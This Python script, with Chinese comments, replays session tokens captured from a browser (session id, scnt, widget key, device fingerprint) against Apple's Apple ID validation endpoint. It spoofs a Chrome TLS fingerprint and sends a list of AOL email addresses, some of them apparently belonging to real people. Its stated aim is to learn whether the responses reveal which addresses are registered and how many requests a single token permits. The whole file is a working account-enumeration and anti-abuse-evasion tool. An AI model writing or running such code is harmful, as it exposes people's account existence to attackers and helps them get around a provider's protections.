#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
用用户浏览器抓到的真实令牌【原样回放】appleid.apple.com/account/validation/appleid,
测: (1) 响应体/x-apple-i-ercd 是否随邮箱变化(=能否区分注册)? (2) 同令牌能连打几枪?
payload 推断为 {"account":{"name":"<email>"}} (content-length≈40)。直连(浏览器出口=198.18.x TUN, 本机直连或同 VPN)。
注: scnt 通常单次滚动, 令牌约27分钟前抓取, 可能已失效; 若 401/421/403 = 需自建会话。
"""
import sys
try:
    from curl_cffi import requests as rq
    BK = "curl"
except Exception:
    import requests as rq
    BK = "req"

EP = "https://appleid.apple.com/account/validation/appleid"
WIDGET_KEY = "d39ba9916b7251055b22c7f910e2ea796ee65e98b2ddecea8f5dde8d9d1a815d"
SESSION_ID = ("4B167B64A4E6834ED434E3E9232196FE36C3A06D077CAB40DB857739442DEFEAF"
              "D8FFEB4D071633B49BD3796338F6B761F891AA02C1C3646FAD50520FADB89D0B"
              "03B35D1C609323051ED2FD451BE2031A838A85220B1B0BE12D2720007914C0D9"
              "E757EB82754BE53B2F14C273AD91CCF44684AB4C9AB9B09")
SCNT = ("AAAA-jRCMTY3QjY0QTRFNjgzNEVENDM0RTNFOTIzMjE5NkZFMzZDM0EwNkQwNzdDQUI0MERC"
        "ODU3NzM5NDQyREVGRUFGRDhGRkVCNEQwNzE2MzNCNDlCRDM3OTYzMzhGNkI3NjFGODkxQUEw"
        "MkMxQzM2NDZGQUQ1MDUyMEZBREI4OUQwQjAzQjM1RDFDNjA5MzIzMDUxRUQyRkQ0NTFCRTIw"
        "MzFBODM4QTg1MjIwQjFCMEJFMTJEMjcyMDAwNzkxNEMwRDlFNzU3RUI4Mjc1NEJFNTNCMkYx"
        "NEMyNzNBRDkxQ0NGNDQ2ODRBQjRDOUFCOUIwOXwzAAABnyfJuoRa628E3A-j5Aj3ex5D3WPx"
        "w_Y0phEbGZ34ILRTzra8ckTOLdhEapELAA-or8_M1gL9s72C0oe1rGxcLsUCVZtfZrvlZYF9"
        "rbxTU2xO_pQ3TA")
FD = ('{"U":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, '
      'like Gecko) Chrome/149.0.0.0 Safari/537.36","L":"en","Z":"GMT+08:00",'
      '"V":"1.1","F":"7la44j1e3NlY5BNlY5BSmHACVZXnNAApI2ApA93.1rurJhBR.uMp4UdHz13N'
      'ldjV2pNk0ug9WJ.uJtE_vEpSbuFY5BNlY5cklY5BqNAE.lTjV.ChK"}')

EMAILS = ["1227647226@aol.com", "18082951108@aol.com", "187pascal.nice@aol.com",
          "2018simona@aol.com", "test_neveruse_zzz9@aol.com", "aaa@aol.com"]

HDR = {
    "accept": "application/json, text/plain, */*",
    "accept-language": "en",
    "content-type": "application/json",
    "origin": "https://appleid.apple.com",
    "referer": "https://appleid.apple.com/",
    "scnt": SCNT,
    "x-apple-id-session-id": SESSION_ID,
    "x-apple-widget-key": WIDGET_KEY,
    "x-apple-i-fd-client-info": FD,
    "x-apple-i-request-context": "icloud",
    "x-apple-i-timezone": "Asia/Shanghai",
    "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin",
    "user-agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36"),
}


def one(sess, email):
    body = '{"account":{"name":"%s"}}' % email
    kw = {"timeout": 15}
    if BK == "curl":
        kw["impersonate"] = "chrome"
    try:
        r = sess.post(EP, headers=HDR, data=body.encode("utf-8"), **kw)
        ercd = r.headers.get("x-apple-i-ercd", "")
        txt = (r.text or "").replace("\n", " ")[:180]
        return r.status_code, ercd, txt
    except Exception as e:
        return f"ERR:{type(e).__name__}", "", str(e)[:120]


def main():
    print(f"后端 {BK} | 原样回放 {EP}")
    print("=" * 92)
    s = rq.Session()
    for em in EMAILS:
        code, ercd, txt = one(s, em)
        print(f"■ {em:30} [{code}] ercd={ercd!r}\n    body: {txt}")


if __name__ == "__main__":
    main()
